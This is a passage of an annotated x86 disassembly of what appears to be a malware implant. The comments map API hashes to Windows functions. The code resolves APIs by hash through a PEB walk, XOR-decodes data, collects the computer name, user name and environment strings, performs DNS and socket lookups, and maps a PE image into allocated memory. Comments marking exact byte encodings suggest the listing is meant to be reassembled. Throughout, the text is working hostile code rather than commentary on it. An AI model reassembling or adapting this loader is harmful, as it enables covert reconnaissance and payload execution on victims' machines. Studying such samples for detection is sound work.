; --- wait logic: WaitForSingleObject((HANDLE)-1, INFINITE) [stack args -1, -1] (blocking wait variant) ---
00001c91: ff 94 24 b4 00 00 00       call dword ptr [esp + 0xb4]
00001c98: 83 ec 08                   sub esp, 8
00001c9b: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00001ca2: ff 94 24 c0 00 00 00       call dword ptr [esp + 0xc0]
00001ca9: 83 ec 04                   sub esp, 4
00001cac: 81 c4 2c 03 00 00          add esp, 0x32c
00001cb2: 5b                         pop ebx
00001cb3: 5e                         pop esi
00001cb4: 5f                         pop edi
00001cb5: 5d                         pop ebp
00001cb6: c3                         ret
00001cb7: 8d 50 ff                   lea edx, [eax - 1]
00001cba: 83 fa 01                   cmp edx, 1
00001cbd: 0f 86 30 02 00 00          jbe 0x1ef3
00001cc3: 83 f8 03                   cmp eax, 3
00001cc6: 0f 84 a0 02 00 00          je 0x1f6c
00001ccc: 8b 56 10                   mov edx, dword ptr [esi + 0x10]
00001ccf: 85 d2                      test edx, edx
00001cd1: 0f 84 4d fd ff ff          je 0x1a24
00001cd7: 8b 4e 0c                   mov ecx, dword ptr [esi + 0xc]
00001cda: 85 c9                      test ecx, ecx
00001cdc: 74 1d                      je 0x1cfb
00001cde: 31 c0                      xor eax, eax
00001ce0: eb 09                      jmp 0x1ceb
00001ce2: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001ce8: 8b 56 10                   mov edx, dword ptr [esi + 0x10]
00001ceb: 30 0c 02                   xor byte ptr [edx + eax], cl
00001cee: 8b 4e 0c                   mov ecx, dword ptr [esi + 0xc]
00001cf1: 83 c0 01                   add eax, 1
00001cf4: 39 c1                      cmp ecx, eax
00001cf6: 77 f0                      ja 0x1ce8
00001cf8: 8b 46 08                   mov eax, dword ptr [esi + 8]
00001cfb: 83 f8 04                   cmp eax, 4
00001cfe: 0f 84 a8 03 00 00          je 0x20ac
00001d04: 8d 50 fb                   lea edx, [eax - 5]
00001d07: 83 fa 01                   cmp edx, 1
00001d0a: 0f 86 f3 02 00 00          jbe 0x2003
00001d10: 83 f8 07                   cmp eax, 7
00001d13: 0f 85 0b fd ff ff          jne 0x1a24
00001d19: 8b 44 24 64                mov eax, dword ptr [esp + 0x64]
00001d1d: c7 44 24 04 20 87 b8 1e    mov dword ptr [esp + 4], 0x1eb88720   ; API hash 0x1eb88720 -> GetEnvironmentStringsA
00001d25: 89 1c 24                   mov dword ptr [esp], ebx
00001d28: 89 44 24 08                mov dword ptr [esp + 8], eax
00001d2c: e8 6f f2 ff ff             call 0xfa0
00001d31: c7 44 24 04 e6 82 88 21    mov dword ptr [esp + 4], 0x218882e6   ; API hash 0x218882e6 -> FreeEnvironmentStringsA
00001d39: 89 84 24 94 00 00 00       mov dword ptr [esp + 0x94], eax
00001d40: 8b 44 24 64                mov eax, dword ptr [esp + 0x64]
00001d44: 89 1c 24                   mov dword ptr [esp], ebx
00001d47: 89 44 24 08                mov dword ptr [esp + 8], eax
00001d4b: e8 50 f2 ff ff             call 0xfa0
00001d50: 89 84 24 98 00 00 00       mov dword ptr [esp + 0x98], eax
00001d57: ff 94 24 94 00 00 00       call dword ptr [esp + 0x94]
00001d5e: 89 c5                      mov ebp, eax
00001d60: 85 c0                      test eax, eax
00001d62: 0f 84 bc fc ff ff          je 0x1a24
00001d68: 80 38 00                   cmp byte ptr [eax], 0
00001d6b: 89 c7                      mov edi, eax
00001d6d: 75 1a                      jne 0x1d89
00001d6f: eb 5d                      jmp 0x1dce
00001d71: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001d78: 89 3c 24                   mov dword ptr [esp], edi
00001d7b: e8 d0 06 00 00             call 0x2450
00001d80: 8d 7c 07 01                lea edi, [edi + eax + 1]
00001d84: 80 3f 00                   cmp byte ptr [edi], 0
00001d87: 74 45                      je 0x1dce
00001d89: 8b 46 10                   mov eax, dword ptr [esi + 0x10]
00001d8c: 89 3c 24                   mov dword ptr [esp], edi
00001d8f: 89 44 24 04                mov dword ptr [esp + 4], eax
00001d93: e8 e8 06 00 00             call 0x2480
00001d98: 85 c0                      test eax, eax
00001d9a: 74 dc                      je 0x1d78
00001d9c: 89 44 24 2c                mov dword ptr [esp + 0x2c], eax
00001da0: 8b 46 10                   mov eax, dword ptr [esi + 0x10]
00001da3: 89 04 24                   mov dword ptr [esp], eax
00001da6: e8 a5 06 00 00             call 0x2450
00001dab: 8b 54 24 2c                mov edx, dword ptr [esp + 0x2c]
00001daf: 8d 7c 02 01                lea edi, [edx + eax + 1]
00001db3: 89 3c 24                   mov dword ptr [esp], edi
00001db6: e8 95 06 00 00             call 0x2450
00001dbb: 89 3c 24                   mov dword ptr [esp], edi
00001dbe: 89 44 24 04                mov dword ptr [esp + 4], eax
00001dc2: e8 49 f8 ff ff             call 0x1610
00001dc7: 89 84 24 5c 01 00 00       mov dword ptr [esp + 0x15c], eax
00001dce: 89 2c 24                   mov dword ptr [esp], ebp
00001dd1: ff 94 24 98 00 00 00       call dword ptr [esp + 0x98]
00001dd8: 83 ec 04                   sub esp, 4
00001ddb: e9 44 fc ff ff             jmp 0x1a24
00001de0: 89 54 24 04                mov dword ptr [esp + 4], edx
00001de4: 89 44 24 08                mov dword ptr [esp + 8], eax
00001de8: 89 1c 24                   mov dword ptr [esp], ebx
00001deb: e8 c0 ef ff ff             call 0xdb0
00001df0: e9 24 fc ff ff             jmp 0x1a19
00001df5: 8b 94 24 7c 01 00 00       mov edx, dword ptr [esp + 0x17c]
00001dfc: 8b 84 24 80 01 00 00       mov eax, dword ptr [esp + 0x180]
00001e03: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00001e0b: 8d 44 02 f8                lea eax, [edx + eax - 8]
00001e0f: 89 04 24                   mov dword ptr [esp], eax
00001e12: e8 f9 f7 ff ff             call 0x1610
00001e17: c7 44 24 2c 08 00 00 00    mov dword ptr [esp + 0x2c], 8
00001e1f: 8b 94 24 5c 01 00 00       mov edx, dword ptr [esp + 0x15c]
00001e26: 89 44 24 30                mov dword ptr [esp + 0x30], eax
00001e2a: e9 1b fc ff ff             jmp 0x1a4a
00001e2f: 8b 5c 24 30                mov ebx, dword ptr [esp + 0x30]
00001e33: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001e39: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001e3d: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001e45: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001e48: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001e4b: 89 04 24                   mov dword ptr [esp], eax
00001e4e: ff 94 24 c4 00 00 00       call dword ptr [esp + 0xc4]
00001e55: 83 ec 0c                   sub esp, 0xc
00001e58: 8b 84 24 5c 01 00 00       mov eax, dword ptr [esp + 0x15c]
00001e5f: e9 f8 fd ff ff             jmp 0x1c5c
00001e64: 8d 44 02 f0                lea eax, [edx + eax - 0x10]
00001e68: e9 dc fc ff ff             jmp 0x1b49
00001e6d: 8b ac 24 7c 01 00 00       mov ebp, dword ptr [esp + 0x17c]
00001e74: 8b 94 24 80 01 00 00       mov edx, dword ptr [esp + 0x180]
00001e7b: 8d 4c 15 f8                lea ecx, [ebp + edx - 8]
00001e7f: 8b 6c 24 2c                mov ebp, dword ptr [esp + 0x2c]
00001e83: 89 4c 24 38                mov dword ptr [esp + 0x38], ecx
00001e87: 85 ed                      test ebp, ebp
00001e89: 7e 50                      jle 0x1edb
00001e8b: 89 c8                      mov eax, ecx
00001e8d: 89 ca                      mov edx, ecx
00001e8f: 89 e9                      mov ecx, ebp
00001e91: 89 74 24 3c                mov dword ptr [esp + 0x3c], esi
00001e95: 01 c1                      add ecx, eax
00001e97: 31 ed                      xor ebp, ebp
00001e99: 31 c0                      xor eax, eax
00001e9b: 89 ce                      mov esi, ecx
00001e9d: 89 f9                      mov ecx, edi
00001e9f: 0f b6 7c 24 37             movzx edi, byte ptr [esp + 0x37]
00001ea4: eb 12                      jmp 0x1eb8
00001ea6: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001ead: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001eb0: 0f b6 8c 04 90 01 00 00    movzx ecx, byte ptr [esp + eax + 0x190]
00001eb8: 83 c0 01                   add eax, 1
00001ebb: 30 0a                      xor byte ptr [edx], cl
00001ebd: 83 f8 04                   cmp eax, 4
00001ec0: 0f 44 c5                   cmove eax, ebp
00001ec3: 83 c2 01                   add edx, 1
00001ec6: 39 d6                      cmp esi, edx
00001ec8: 75 e6                      jne 0x1eb0
00001eca: 89 f8                      mov eax, edi
00001ecc: 8b 74 24 3c                mov esi, dword ptr [esp + 0x3c]
00001ed0: 88 44 24 37                mov byte ptr [esp + 0x37], al
00001ed4: 8b 84 24 88 01 00 00       mov eax, dword ptr [esp + 0x188]
00001edb: 8b 7c 24 2c                mov edi, dword ptr [esp + 0x2c]
00001edf: 8b 94 24 8c 01 00 00       mov edx, dword ptr [esp + 0x18c]
00001ee6: 89 7c 24 10                mov dword ptr [esp + 0x10], edi
00001eea: 8b 7c 24 38                mov edi, dword ptr [esp + 0x38]
00001eee: e9 91 fb ff ff             jmp 0x1a84
00001ef3: 8b 44 24 64                mov eax, dword ptr [esp + 0x64]
00001ef7: c7 44 24 04 2b e8 d4 e1    mov dword ptr [esp + 4], 0xe1d4e82b   ; API hash 0xe1d4e82b -> GetComputerNameExA
00001eff: 89 1c 24                   mov dword ptr [esp], ebx
00001f02: 89 44 24 08                mov dword ptr [esp + 8], eax
00001f06: e8 95 f0 ff ff             call 0xfa0
00001f0b: c7 44 24 04 04 01 00 00    mov dword ptr [esp + 4], 0x104
00001f13: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00001f1a: 89 84 24 b0 00 00 00       mov dword ptr [esp + 0xb0], eax
00001f21: e8 ea f6 ff ff             call 0x1610
00001f26: 31 d2                      xor edx, edx
00001f28: 8d 8c 24 90 01 00 00       lea ecx, [esp + 0x190]
00001f2f: c7 84 24 90 01 00 00 04 01 00 00 mov dword ptr [esp + 0x190], 0x104
00001f3a: 83 7e 08 01                cmp dword ptr [esi + 8], 1
00001f3e: 89 84 24 5c 01 00 00       mov dword ptr [esp + 0x15c], eax
00001f45: 0f 94 c2                   sete dl
00001f48: 89 4c 24 08                mov dword ptr [esp + 8], ecx
00001f4c: 83 c2 01                   add edx, 1
00001f4f: 89 44 24 04                mov dword ptr [esp + 4], eax
00001f53: 89 14 24                   mov dword ptr [esp], edx
00001f56: ff 94 24 b0 00 00 00       call dword ptr [esp + 0xb0]
00001f5d: 83 ec 0c                   sub esp, 0xc
00001f60: 8b 84 24 5c 01 00 00       mov eax, dword ptr [esp + 0x15c]
00001f67: e9 bf fa ff ff             jmp 0x1a2b
00001f6c: 8d 84 24 90 01 00 00       lea eax, [esp + 0x190]
00001f73: 89 1c 24                   mov dword ptr [esp], ebx
00001f76: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00001f7e: 89 44 24 04                mov dword ptr [esp + 4], eax
00001f82: c7 84 24 90 01 00 00 61 64 76 61 mov dword ptr [esp + 0x190], 0x61766461   ; literal "adva"
00001f8d: c7 84 24 94 01 00 00 70 69 33 32 mov dword ptr [esp + 0x194], 0x32336970   ; literal "pi32"
00001f98: c6 84 24 98 01 00 00 00    mov byte ptr [esp + 0x198], 0
00001fa0: e8 bb ee ff ff             call 0xe60
00001fa5: 89 44 24 6c                mov dword ptr [esp + 0x6c], eax
00001fa9: 85 c0                      test eax, eax
00001fab: 0f 84 73 fa ff ff          je 0x1a24
00001fb1: 89 44 24 08                mov dword ptr [esp + 8], eax
00001fb5: c7 44 24 04 07 90 b6 81    mov dword ptr [esp + 4], 0x81b69007   ; API hash 0x81b69007 -> GetUserNameA
00001fbd: 89 1c 24                   mov dword ptr [esp], ebx
00001fc0: e8 db ef ff ff             call 0xfa0
00001fc5: c7 44 24 04 04 01 00 00    mov dword ptr [esp + 4], 0x104
00001fcd: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00001fd4: 89 44 24 78                mov dword ptr [esp + 0x78], eax
00001fd8: e8 33 f6 ff ff             call 0x1610
00001fdd: 8d 54 24 48                lea edx, [esp + 0x48]
00001fe1: c7 44 24 48 04 01 00 00    mov dword ptr [esp + 0x48], 0x104
00001fe9: 89 84 24 5c 01 00 00       mov dword ptr [esp + 0x15c], eax
00001ff0: 89 54 24 04                mov dword ptr [esp + 4], edx
00001ff4: 89 04 24                   mov dword ptr [esp], eax
00001ff7: ff 54 24 78                call dword ptr [esp + 0x78]
00001ffb: 83 ec 08                   sub esp, 8
00001ffe: e9 21 fa ff ff             jmp 0x1a24
00002003: 8d 84 24 90 01 00 00       lea eax, [esp + 0x190]
0000200a: 89 1c 24                   mov dword ptr [esp], ebx
0000200d: bf 70 69 00 00             mov edi, 0x6970
00002012: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
0000201a: 89 44 24 04                mov dword ptr [esp + 4], eax
0000201e: c7 84 24 90 01 00 00 64 6e 73 61 mov dword ptr [esp + 0x190], 0x61736e64   ; literal "dnsa"
00002029: 66 89 bc 24 94 01 00 00    mov word ptr [esp + 0x194], di
00002031: c6 84 24 96 01 00 00 00    mov byte ptr [esp + 0x196], 0
00002039: e8 22 ee ff ff             call 0xe60
0000203e: c7 44 24 04 e2 48 ca f9    mov dword ptr [esp + 4], 0xf9ca48e2   ; API hash 0xf9ca48e2 -> DnsQuery_A
00002046: 89 44 24 08                mov dword ptr [esp + 8], eax
0000204a: 89 1c 24                   mov dword ptr [esp], ebx
0000204d: 89 44 24 74                mov dword ptr [esp + 0x74], eax
00002051: e8 4a ef ff ff             call 0xfa0
00002056: c7 44 24 04 3a c7 49 1d    mov dword ptr [esp + 4], 0x1d49c73a   ; API hash 0x1d49c73a -> DnsFree
0000205e: 89 84 24 8c 00 00 00       mov dword ptr [esp + 0x8c], eax
00002065: 8b 44 24 74                mov eax, dword ptr [esp + 0x74]
00002069: 89 1c 24                   mov dword ptr [esp], ebx
0000206c: 89 44 24 08                mov dword ptr [esp + 8], eax
00002070: e8 2b ef ff ff             call 0xfa0
00002075: 83 7e 08 06                cmp dword ptr [esi + 8], 6
00002079: ba 10 00 00 00             mov edx, 0x10
0000207e: 89 84 24 90 00 00 00       mov dword ptr [esp + 0x90], eax
00002085: b8 05 00 00 00             mov eax, 5
0000208a: 0f 44 c2                   cmove eax, edx
0000208d: 8b 56 10                   mov edx, dword ptr [esi + 0x10]
00002090: 89 1c 24                   mov dword ptr [esp], ebx
00002093: 89 54 24 08                mov dword ptr [esp + 8], edx
00002097: 89 44 24 04                mov dword ptr [esp + 4], eax
0000209b: e8 10 ee ff ff             call 0xeb0
000020a0: 89 84 24 5c 01 00 00       mov dword ptr [esp + 0x15c], eax
000020a7: e9 7f f9 ff ff             jmp 0x1a2b
000020ac: 8d 44 24 48                lea eax, [esp + 0x48]
000020b0: 89 1c 24                   mov dword ptr [esp], ebx
000020b3: bd 33 32 00 00             mov ebp, 0x3233
000020b8: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
000020c0: 89 44 24 04                mov dword ptr [esp + 4], eax
000020c4: c7 44 24 48 77 73 32 5f    mov dword ptr [esp + 0x48], 0x5f327377   ; literal "ws2_"
000020cc: 66 89 6c 24 4c             mov word ptr [esp + 0x4c], bp
000020d1: c6 44 24 4e 00             mov byte ptr [esp + 0x4e], 0
000020d6: e8 85 ed ff ff             call 0xe60
000020db: c7 44 24 04 bf cd 70 54    mov dword ptr [esp + 4], 0x5470cdbf   ; API hash 0x5470cdbf -> WSAStartup
000020e3: 89 44 24 08                mov dword ptr [esp + 8], eax
000020e7: 89 1c 24                   mov dword ptr [esp], ebx
000020ea: 89 44 24 70                mov dword ptr [esp + 0x70], eax
000020ee: e8 ad ee ff ff             call 0xfa0
000020f3: c7 44 24 04 7c 5d 59 2d    mov dword ptr [esp + 4], 0x2d595d7c   ; API hash 0x2d595d7c -> WSACleanup; literal "|]Y-"
000020fb: 89 44 24 7c                mov dword ptr [esp + 0x7c], eax
000020ff: 8b 44 24 70                mov eax, dword ptr [esp + 0x70]
00002103: 89 1c 24                   mov dword ptr [esp], ebx
00002106: 89 44 24 08                mov dword ptr [esp + 8], eax
0000210a: e8 91 ee ff ff             call 0xfa0
0000210f: c7 44 24 04 42 fb ae 33    mov dword ptr [esp + 4], 0x33aefb42   ; API hash 0x33aefb42 -> gethostbyname
00002117: 89 84 24 80 00 00 00       mov dword ptr [esp + 0x80], eax
0000211e: 8b 44 24 70                mov eax, dword ptr [esp + 0x70]
00002122: 89 1c 24                   mov dword ptr [esp], ebx
00002125: 89 44 24 08                mov dword ptr [esp + 8], eax
00002129: e8 72 ee ff ff             call 0xfa0
0000212e: c7 44 24 04 2c 9a fb c8    mov dword ptr [esp + 4], 0xc8fb9a2c   ; API hash 0xc8fb9a2c -> inet_ntoa
00002136: 89 84 24 84 00 00 00       mov dword ptr [esp + 0x84], eax
0000213d: 8b 44 24 70                mov eax, dword ptr [esp + 0x70]
00002141: 89 1c 24                   mov dword ptr [esp], ebx
00002144: 89 44 24 08                mov dword ptr [esp + 8], eax
00002148: e8 53 ee ff ff             call 0xfa0
0000214d: c7 04 24 02 02 00 00       mov dword ptr [esp], 0x202
00002154: 89 84 24 88 00 00 00       mov dword ptr [esp + 0x88], eax
0000215b: 8d 84 24 90 01 00 00       lea eax, [esp + 0x190]
00002162: 89 44 24 04                mov dword ptr [esp + 4], eax
00002166: ff 54 24 7c                call dword ptr [esp + 0x7c]
0000216a: 83 ec 08                   sub esp, 8
0000216d: 85 c0                      test eax, eax
0000216f: 75 49                      jne 0x21ba
00002171: 8b 46 10                   mov eax, dword ptr [esi + 0x10]
00002174: 89 04 24                   mov dword ptr [esp], eax
00002177: ff 94 24 84 00 00 00       call dword ptr [esp + 0x84]
0000217e: 83 ec 04                   sub esp, 4
00002181: 85 c0                      test eax, eax
00002183: 74 35                      je 0x21ba
00002185: 8b 40 0c                   mov eax, dword ptr [eax + 0xc]
00002188: 8b 00                      mov eax, dword ptr [eax]
0000218a: 85 c0                      test eax, eax
0000218c: 74 2c                      je 0x21ba
0000218e: 8b 00                      mov eax, dword ptr [eax]
00002190: 89 04 24                   mov dword ptr [esp], eax
00002193: ff 94 24 88 00 00 00       call dword ptr [esp + 0x88]
0000219a: 83 ec 04                   sub esp, 4
0000219d: 89 c7                      mov edi, eax
0000219f: 89 04 24                   mov dword ptr [esp], eax
000021a2: e8 a9 02 00 00             call 0x2450
000021a7: 89 3c 24                   mov dword ptr [esp], edi
000021aa: 89 44 24 04                mov dword ptr [esp + 4], eax
000021ae: e8 5d f4 ff ff             call 0x1610
000021b3: 89 84 24 5c 01 00 00       mov dword ptr [esp + 0x15c], eax
000021ba: ff 94 24 80 00 00 00       call dword ptr [esp + 0x80]
000021c1: 8b 84 24 5c 01 00 00       mov eax, dword ptr [esp + 0x15c]
000021c8: e9 5e f8 ff ff             jmp 0x1a2b
000021cd: 90                         nop
000021ce: 90                         nop
000021cf: 90                         nop
000021d0: 55                         push ebp
000021d1: 57                         push edi
000021d2: 56                         push esi
000021d3: 53                         push ebx
000021d4: 83 ec 3c                   sub esp, 0x3c
000021d7: 8b 6c 24 60                mov ebp, dword ptr [esp + 0x60]
000021db: 8b 7c 24 50                mov edi, dword ptr [esp + 0x50]
000021df: 8b 74 24 54                mov esi, dword ptr [esp + 0x54]
000021e3: 8b 5c 24 64                mov ebx, dword ptr [esp + 0x64]
000021e7: 8b 95 28 01 00 00          mov edx, dword ptr [ebp + 0x128]
000021ed: 85 d2                      test edx, edx
000021ef: 75 17                      jne 0x2208
000021f1: 8b 06                      mov eax, dword ptr [esi]
000021f3: 85 c0                      test eax, eax
000021f5: 0f 84 a5 00 00 00          je 0x22a0
000021fb: 83 c4 3c                   add esp, 0x3c
000021fe: 5b                         pop ebx
000021ff: 5e                         pop esi
00002200: 5f                         pop edi
00002201: 5d                         pop ebp
00002202: c3                         ret
00002203: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002207: 90                         nop
00002208: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00002210: 8b 85 2c 01 00 00          mov eax, dword ptr [ebp + 0x12c]
00002216: 89 2c 24                   mov dword ptr [esp], ebp
00002219: 89 44 24 04                mov dword ptr [esp + 4], eax
0000221d: e8 3e ec ff ff             call 0xe60
00002222: 89 07                      mov dword ptr [edi], eax
00002224: 03 40 3c                   add eax, dword ptr [eax + 0x3c]
00002227: 8b 48 50                   mov ecx, dword ptr [eax + 0x50]
0000222a: 8b 50 2c                   mov edx, dword ptr [eax + 0x2c]
0000222d: 8b 40 1c                   mov eax, dword ptr [eax + 0x1c]
00002230: 89 53 38                   mov dword ptr [ebx + 0x38], edx
00002233: 89 43 34                   mov dword ptr [ebx + 0x34], eax
00002236: 89 4b 30                   mov dword ptr [ebx + 0x30], ecx
00002239: 89 4c 24 04                mov dword ptr [esp + 4], ecx
0000223d: 8b 07                      mov eax, dword ptr [edi]
0000223f: 89 4c 24 28                mov dword ptr [esp + 0x28], ecx
00002243: 89 04 24                   mov dword ptr [esp], eax
00002246: e8 c5 f3 ff ff             call 0x1610
0000224b: 89 43 2c                   mov dword ptr [ebx + 0x2c], eax
0000224e: 8b 07                      mov eax, dword ptr [edi]
00002250: 85 c0                      test eax, eax
00002252: 74 9d                      je 0x21f1
00002254: 89 43 28                   mov dword ptr [ebx + 0x28], eax
00002257: 8d 44 24 2c                lea eax, [esp + 0x2c]
0000225b: 89 44 24 14                mov dword ptr [esp + 0x14], eax
0000225f: 8d 44 24 28                lea eax, [esp + 0x28]
00002263: c7 44 24 10 04 00 00 00    mov dword ptr [esp + 0x10], 4
0000226b: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000226f: 89 7c 24 08                mov dword ptr [esp + 8], edi
00002273: c7 44 24 04 ff ff ff ff    mov dword ptr [esp + 4], 0xffffffff
0000227b: 89 2c 24                   mov dword ptr [esp], ebp
0000227e: c7 44 24 2c 00 00 00 00    mov dword ptr [esp + 0x2c], 0
00002286: e8 f5 06 00 00             call 0x2980
0000228b: 85 c0                      test eax, eax
0000228d: 75 11                      jne 0x22a0
0000228f: 8b 07                      mov eax, dword ptr [edi]
00002291: 89 06                      mov dword ptr [esi], eax
00002293: 85 c0                      test eax, eax
00002295: 0f 85 60 ff ff ff          jne 0x21fb
0000229b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000229f: 90                         nop
000022a0: 8b 45 00                   mov eax, dword ptr [ebp]
000022a3: c7 44 24 04 11 15 41 df    mov dword ptr [esp + 4], 0xdf411511   ; API hash 0xdf411511 -> NtAllocateVirtualMemory
000022ab: 89 2c 24                   mov dword ptr [esp], ebp
000022ae: 89 44 24 08                mov dword ptr [esp + 8], eax
000022b2: e8 e9 ec ff ff             call 0xfa0
000022b7: 89 85 a4 00 00 00          mov dword ptr [ebp + 0xa4], eax
000022bd: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
000022c5: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000022cd: 89 04 24                   mov dword ptr [esp], eax
000022d0: e8 4b f2 ff ff             call 0x1520
000022d5: 66 89 85 a8 00 00 00       mov word ptr [ebp + 0xa8], ax
000022dc: 8b 85 a4 00 00 00          mov eax, dword ptr [ebp + 0xa4]
000022e2: 89 04 24                   mov dword ptr [esp], eax
000022e5: e8 e6 ee ff ff             call 0x11d0
000022ea: 89 85 ac 00 00 00          mov dword ptr [ebp + 0xac], eax
000022f0: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
000022f4: c7 44 24 18 04 00 00 00    mov dword ptr [esp + 0x18], 4
000022fc: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00002300: 8b 44 24 58                mov eax, dword ptr [esp + 0x58]
00002304: c7 44 24 14 00 30 00 00    mov dword ptr [esp + 0x14], 0x3000
0000230c: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
00002314: 89 44 24 08                mov dword ptr [esp + 8], eax
00002318: c7 44 24 04 ff ff ff ff    mov dword ptr [esp + 4], 0xffffffff
00002320: 89 2c 24                   mov dword ptr [esp], ebp
00002323: e8 48 04 00 00             call 0x2770
00002328: 85 c0                      test eax, eax
0000232a: 0f 85 cb fe ff ff          jne 0x21fb
00002330: 8b 44 24 58                mov eax, dword ptr [esp + 0x58]
00002334: 8b 00                      mov eax, dword ptr [eax]
00002336: 89 06                      mov dword ptr [esi], eax
00002338: 83 c4 3c                   add esp, 0x3c
0000233b: 5b                         pop ebx
0000233c: 5e                         pop esi
0000233d: 5f                         pop edi
0000233e: 5d                         pop ebp
0000233f: c3                         ret
00002340: 55                         push ebp
00002341: 31 c9                      xor ecx, ecx
00002343: 57                         push edi
00002344: 56                         push esi
00002345: 53                         push ebx
00002346: 83 ec 0c                   sub esp, 0xc
00002349: 8b 44 24 20                mov eax, dword ptr [esp + 0x20]
0000234d: 85 c0                      test eax, eax
0000234f: 74 5c                      je 0x23ad
00002351: 8d 50 01                   lea edx, [eax + 1]
00002354: 0f b6 00                   movzx eax, byte ptr [eax]
00002357: 84 c0                      test al, al
00002359: 74 52                      je 0x23ad
0000235b: 31 c9                      xor ecx, ecx
0000235d: 31 db                      xor ebx, ebx
0000235f: 89 d5                      mov ebp, edx
00002361: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002368: 89 c2                      mov edx, eax
0000236a: 89 ce                      mov esi, ecx
0000236c: 89 df                      mov edi, ebx
0000236e: 83 c5 01                   add ebp, 1
00002371: c1 e6 04                   shl esi, 4
00002374: 83 e2 0f                   and edx, 0xf
00002377: 0f a4 cf 04                shld edi, ecx, 4
0000237b: 88 14 24                   mov byte ptr [esp], dl
0000237e: 89 c2                      mov edx, eax
00002380: c0 f8 03                   sar al, 3
00002383: c0 fa 06                   sar dl, 6
00002386: 83 e0 08                   and eax, 8
00002389: 02 14 24                   add dl, byte ptr [esp]
0000238c: 09 d0                      or eax, edx
0000238e: 0f be c0                   movsx eax, al
00002391: 99                         cdq
00002392: 89 04 24                   mov dword ptr [esp], eax
00002395: 09 f0                      or eax, esi
00002397: 89 54 24 04                mov dword ptr [esp + 4], edx
0000239b: 89 c1                      mov ecx, eax
0000239d: 8b 44 24 04                mov eax, dword ptr [esp + 4]
000023a1: 09 f8                      or eax, edi
000023a3: 89 c3                      mov ebx, eax
000023a5: 0f b6 45 ff                movzx eax, byte ptr [ebp - 1]
000023a9: 84 c0                      test al, al
000023ab: 75 bb                      jne 0x2368
000023ad: 83 c4 0c                   add esp, 0xc
000023b0: 89 c8                      mov eax, ecx
000023b2: 5b                         pop ebx
000023b3: 5e                         pop esi
000023b4: 5f                         pop edi
000023b5: 5d                         pop ebp
000023b6: c3                         ret
000023b7: 90                         nop
000023b8: 90                         nop
000023b9: 90                         nop
000023ba: 90                         nop
000023bb: 90                         nop
000023bc: 90                         nop
000023bd: 90                         nop
000023be: 90                         nop
000023bf: 90                         nop
000023c0: 57                         push edi
000023c1: 56                         push esi
000023c2: 8b 44 24 0c                mov eax, dword ptr [esp + 0xc]
000023c6: 8b 74 24 10                mov esi, dword ptr [esp + 0x10]
000023ca: 8b 4c 24 14                mov ecx, dword ptr [esp + 0x14]
000023ce: 85 c0                      test eax, eax
000023d0: 74 1e                      je 0x23f0
000023d2: 85 f6                      test esi, esi
000023d4: 74 1a                      je 0x23f0
000023d6: 8d 14 08                   lea edx, [eax + ecx]
000023d9: 89 c7                      mov edi, eax
000023db: 85 c9                      test ecx, ecx
000023dd: 74 06                      je 0x23e5
000023df: 90                         nop
000023e0: a4                         movsb byte ptr es:[edi], byte ptr [esi]
000023e1: 39 d7                      cmp edi, edx
000023e3: 75 fb                      jne 0x23e0
000023e5: 5e                         pop esi
000023e6: 5f                         pop edi
000023e7: c3                         ret
000023e8: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000023ef: 90                         nop
000023f0: 31 c0                      xor eax, eax
000023f2: 5e                         pop esi
000023f3: 5f                         pop edi
000023f4: c3                         ret
000023f5: 90                         nop
000023f6: 90                         nop
000023f7: 90                         nop
000023f8: 90                         nop
000023f9: 90                         nop
000023fa: 90                         nop
000023fb: 90                         nop
000023fc: 90                         nop
000023fd: 90                         nop
000023fe: 90                         nop
000023ff: 90                         nop
00002400: 56                         push esi
00002401: 31 c0                      xor eax, eax
00002403: 53                         push ebx
00002404: 8b 5c 24 0c                mov ebx, dword ptr [esp + 0xc]
00002408: 8b 74 24 10                mov esi, dword ptr [esp + 0x10]
0000240c: 85 db                      test ebx, ebx
0000240e: 74 28                      je 0x2438
00002410: 85 f6                      test esi, esi
00002412: 75 13                      jne 0x2427
00002414: eb 22                      jmp 0x2438
00002416: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000241d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002420: 83 c0 01                   add eax, 1
00002423: 38 ca                      cmp dl, cl
00002425: 75 19                      jne 0x2440
00002427: 0f b6 14 03                movzx edx, byte ptr [ebx + eax]
0000242b: 0f b6 0c 06                movzx ecx, byte ptr [esi + eax]
0000242f: 84 d2                      test dl, dl
00002431: 75 ed                      jne 0x2420
00002433: 0f b6 c1                   movzx eax, cl
00002436: f7 d8                      neg eax
00002438: 5b                         pop ebx
00002439: 5e                         pop esi
0000243a: c3                         ret
0000243b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000243f: 90                         nop
